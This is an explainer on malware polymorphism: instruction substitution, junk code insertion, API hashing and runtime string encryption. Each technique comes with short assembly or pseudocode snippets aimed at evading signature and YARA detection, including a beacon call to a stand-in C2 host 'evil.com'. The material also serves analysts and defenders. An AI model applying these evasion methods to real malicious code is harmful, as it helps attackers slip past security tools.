

# Polymorphism Techniques in Malware Development

Polymorphism refers to the ability of malware to alter its internal structure (code, signatures, or layout) while maintaining identical functionality. This is primarily used to evade signature-based detection and static analysis. Below are four common mutation techniques with examples and rigorous reasoning.

---

## 1. Instruction Substitution
**Description:**  
Replacing a standard instruction with a different instruction or a sequence of instructions that produce the exact same CPU state and result. This changes the machine code bytes without altering the logical flow.

**Code Example (x86 Assembly):**
*Original:*
```assembly
MOV EAX, 1
```
*Mutated:*
```assembly
XOR EAX, EAX
INC EAX
```
**Reasoning:**  
`XOR EAX, EAX` efficiently clears the `EAX` register (sets it to `0`), and `INC EAX` increments it by `1`. The final value in `EAX` is identical to the original `MOV` instruction. However, the binary representation changes from a single `B8 01 00 00 00` opcode to `31 C0` followed by `40`, successfully bypassing byte-pattern signature matches.

---

## 2. Dead Code (Junk Code) Insertion
**Description:**  
Injecting blocks of executable code that are executed during runtime but do not affect the program's state or final output. This is often achieved by modifying and restoring registers, or pushing/popping values to the stack in a reversed order.

**Code Example (x86 Assembly):**
*Original:*
```assembly
ADD EBX, 10
```
*Mutated:*
```assembly
PUSH ECX
XOR ECX, ECX
INC ECX
INC ECX
POP ECX
ADD EBX, 10
```
**Reasoning:**  
The `ECX` register is pushed onto the stack, arbitrarily modified (`0 → 1 → 2`), and then immediately restored to its original value via `POP`. The critical operation `ADD EBX, 10` executes exactly as before, but the executable file now contains dozens or hundreds of harmless instructions, diluting the signature and complicating static disassembly.

---

## 3. API Hashing / Dynamic Resolution
**Description:**  
Instead of importing functions via the Import Address Table (IAT), which leaves static artifacts, the malware computes a hash of the target API name at compile time or stores it encrypted. At runtime, it iterates over the loaded modules to resolve the function address dynamically using a custom hash-matching routine.

**Code Example (C-like Pseudocode):**
*Original:*
```c
GetProcAddress(GetModuleHandle("ntdll.dll"), "NtAllocateVirtualMemory");
```
*Mutated:*
```c
DWORD targetHash = 0x8B4A2C1F; // Pre-computed hash of API name
HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
LPVOID pApi = ResolveAPIByHash(hNtdll, targetHash); // Custom iterator loop
((tFunc)pApi)(...); // Dynamic call
```
**Reasoning:**  
Static scanners look for known API strings in the `.idata` section or disassembled calls. By hashing the name and resolving it dynamically, the string `"NtAllocateVirtualMemory"` never appears in plaintext in the binary. The functionality remains identical, but the IAT is left empty, evading heuristic and signature-based IAT analysis.

---

## 4. Runtime String Encryption
**Description:**  
Sensitive strings (e.g., C2 server URLs, file paths, command payloads) are stored in the binary in an encrypted or scrambled form. A built-in decryption routine is executed just before the string is used, placing the plaintext only into volatile memory at runtime.

**Code Example (Assembly/C Hybrid):**
*Original:*
```assembly
PUSH offset "http://evil.com/beacon"
CALL http_connect
```
*Mutated:*
```assembly
; Encrypted payload stored as raw bytes: 0x4A, 0x2B, 0xFF...
PUSH 0x4A
PUSH 0x2B
; ... more pushes ...
POP EAX
CALL DecryptRoutine      ; Custom XOR or substitution decoder
PUSH EAX                 ; EAX now points to decrypted URL in memory
CALL http_connect
```
**Reasoning:**  
Static analysis tools scanning for known malicious URLs or domains will only see cryptographic garbage. The string is only materialized in RAM after the `DecryptRoutine` executes. This preserves the functional behavior (connecting to the C2) while completely mutating the persistent binary artifact, effectively bypassing YARA rules and URL-based blacklists.